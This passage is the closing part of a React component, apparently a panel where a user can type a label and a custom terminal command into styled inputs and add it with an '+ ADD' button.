        <div style={{ fontSize: 9, color: '#334455', letterSpacing: 1, marginBottom: 6 }}>⚙ CUSTOM COMMAND</div>
        <div style={{ display: 'grid', gridTemplateColumns: '140px 1fr auto', gap: 6 }}>
          <input
            placeholder="Label (optional)"
            value={customLabel}
            onChange={e => setCustomLabel(e.target.value)}
            style={{ background: BG3, border: `1px solid ${BORDER}`, color: '#778899', padding: '5px 8px', borderRadius: 4, fontSize: 10, fontFamily: 'monospace', outline: 'none' }}
          />
          <input
            placeholder="Enter any terminal command..."
            value={customCmd}
            onChange={e => setCustomCmd(e.target.value)}
            onKeyDown={e => e.key === 'Enter' && handleCustom()}
            style={{ background: BG3, border: `1px solid #ffaa0044`, color: '#ffaa00', padding: '5px 8px', borderRadius: 4, fontSize: 10, fontFamily: 'monospace', outline: 'none' }}
          />
          <button onClick={handleCustom} style={{ background: '#0a0800', border: '1px solid #ffaa0066', color: '#ffaa00', padding: '5px 12px', borderRadius: 4, cursor: 'pointer', fontSize: 9, letterSpacing: 1 }}>
            + ADD
          </button>
        </div>
      </div>
    </div>
  );
}
